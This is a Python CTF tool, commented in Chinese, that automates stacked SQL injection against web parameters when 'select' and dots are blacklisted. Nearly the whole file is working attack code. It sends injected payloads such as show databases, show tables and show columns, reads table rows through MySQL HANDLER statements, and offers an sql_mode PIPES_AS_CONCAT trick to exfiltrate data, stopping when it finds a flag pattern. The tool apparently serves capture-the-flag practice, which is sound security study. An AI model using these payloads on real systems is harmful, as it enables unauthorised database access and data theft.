#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
web_sqli_stack.py —— 堆叠注入 / select 被过滤时的「换读取原语」

归约
----
过滤词表画的是「提交的字符」的边界，不是「能做什么」的边界。
当 `select|update|...|\\.` 被禁（连点号都禁，information_schema.tables 直接用不了），
不要去找绕过字典，而是问：**有没有一条不依赖 select 的等价读取路径？**
  - SHOW DATABASES / SHOW TABLES / SHOW COLUMNS  → 元数据照常可读
  - HANDLER <tbl> OPEN; HANDLER <tbl> READ FIRST → 不写 select 直接读行
  - 改表名 / 改 sql_mode → 让后端那条固有查询把数据吐出来

两种题面形态
------------
A) 堆叠注入（multi_query）：`1';show databases;#` 出结果，但 `select` 被黑名单拦
   → auto 模式：show tables → show columns → HANDLER read first
B) 输入被拼成表达式列表：`select <query>||flag from Flag`（`||` 默认逻辑或）
   → `--expr '*,1'` 展开原表列；或 `--expr '1;set sql_mode=PIPES_AS_CONCAT;select 1'`
     把 `||` 改成字符串拼接，第二条语句拼出 flag

用法
----
  python web_sqli_stack.py --url http://T/ --param inject --probe
  python web_sqli_stack.py --url http://T/ --param inject
  python web_sqli_stack.py --url http://T/ --param inject --handler-table 1919810931114514
  python web_sqli_stack.py --url http://T/ --param query --expr '*,1' --method POST
"""
import argparse
import os
import re
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(
    r"(CTF2\{[^}]*\}|DASCTF\{[^}]*\}|flag\{[^}]*\}|FLAG\{[^}]*\})", re.I)
ERR_RE = re.compile(r"SQL syntax|Unknown column|near '|doesn't exist|preg_match", re.I)


def req(url, param, value, method, extra, timeout):
    d = dict(extra or {})
    d[param] = value
    body = None
    if method.upper() == "GET":
        full = url + ("&" if "?" in url else "?") + urllib.parse.urlencode(d)
    else:
        full = url
        body = urllib.parse.urlencode(d).encode()
    r = urllib.request.Request(full, data=body, headers={"User-Agent": "ctf-tool/1.0"})
    with urllib.request.urlopen(r, timeout=timeout) as f:
        return f.read().decode("utf-8", "replace")


def flat(t):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", t)).strip()


def hit(t, label=""):
    m = FLAG_RE.search(t)
    if m:
        print("\n=== FLAG ===%s\n%s" % ((" (" + label + ")") if label else "", m.group(1)))
        sys.stdout.flush()
        os._exit(0)


def main():
    a = build_args()
    R = lambda v: req(a.url, a.param, v, a.method, a.extra, a.timeout)

    print("[*] 1) 形状探测：基线 / 单引号 / 堆叠 / select 过滤")
    base = R("1")
    quote = R("1'")
    stack = R("1';show databases;#")
    sel = R("1';select 1;#")
    stacked = ("information_schema" in stack) or (len(stack) > len(base) + 40)
    select_blocked = bool(re.search(r"preg_match|select.*blacklist|过滤", sel, re.I))
    print("    基线 size=%d | 单引号报错=%s | 堆叠可用=%s | select 被拦=%s"
          % (len(base), bool(ERR_RE.search(quote)), stacked, select_blocked))
    if a.probe:
        print("    [堆叠响应样本] %s" % flat(stack)[-220:])
        print("    [select 响应样本] %s" % flat(sel)[-220:])
        return 0
    hit(base)

    if a.expr:
        print("[*] 2) --expr 表达式模式：%s" % a.expr)
        t = R(a.expr)
        print("    %s" % flat(t)[-260:])
        hit(t, "expr")
        return 1

    if not stacked:
        print("[!] 堆叠似乎不可用；改试 --expr 表达式形态（后端可能是 select 拼接）")
        return 1

    print("[*] 2) show tables")
    t = R("1';show tables;#")
    print("    %s" % flat(t)[-260:])
    hit(t)
    # PHP var_dump 形态：string(16) "1919810931114514"；也兼容纯逗号串
    # 堆叠响应里第一段是原查询（基线）的结果，后面才是 show tables；
    # 不剔掉基线值就会把数据值（如 hahahah）误当表名 → 探针无区分度
    base_vals = set(re.findall(r'string\(\d+\)\s*"([^"]*)"', base))
    tables = [x for x in re.findall(r'string\(\d+\)\s*"([A-Za-z0-9_]+)"', t)
              if len(x) > 1 and x not in base_vals]
    if not tables:
        m = re.search(r"([A-Za-z_][A-Za-z0-9_]*(?:,[A-Za-z_][A-Za-z0-9_]*)+)", flat(t))
        tables = m.group(1).split(",") if m else []
    print("    表: %s" % tables)

    todo = [a.handler_table] if a.handler_table else tables
    print("[*] 3) HANDLER 读首行（不写 select、不含点号）")
    for tb in todo:
        tb = tb.strip("`'\" ")
        if not tb:
            continue
        cols = R("1';show columns from `%s`;#" % tb)
        cname = [x for x in re.findall(r'string\(\d+\)\s*"([A-Za-z_][A-Za-z0-9_]*)"', cols)
                 if x not in base_vals and x.upper() not in ("NO", "YES", "NULL", "PRI")]
        print("    [%s] 列: %s" % (tb, cname[:6]))
        q = "1';handler `%s` open;handler `%s` read first;#" % (tb, tb)
        r = R(q)
        print("    [handler] %s" % flat(r)[-220:])
        hit(r, "handler:" + tb)
    print("[!] 未直接命中；可用 --expr 试改 sql_mode / 改表名路线")
    return 1


def build_args():
    p = argparse.ArgumentParser(description="堆叠注入与 select 过滤下的等价读取通道")
    p.add_argument("--url", required=True)
    p.add_argument("--param", default="inject")
    p.add_argument("--extra", nargs="*", default=[])
    p.add_argument("--method", default="GET", choices=["GET", "POST"])
    p.add_argument("--timeout", type=int, default=15)
    p.add_argument("--probe", action="store_true", help="只画过滤规则")
    p.add_argument("--expr", help="直接提交表达式（形态 B：*,1 / sql_mode）")
    p.add_argument("--handler-table", help="只 HANDLER 读指定表")
    a = p.parse_args()
    a.extra = dict(x.split("=", 1) for x in a.extra if "=" in x)
    return a


if __name__ == "__main__":
    sys.exit(main())
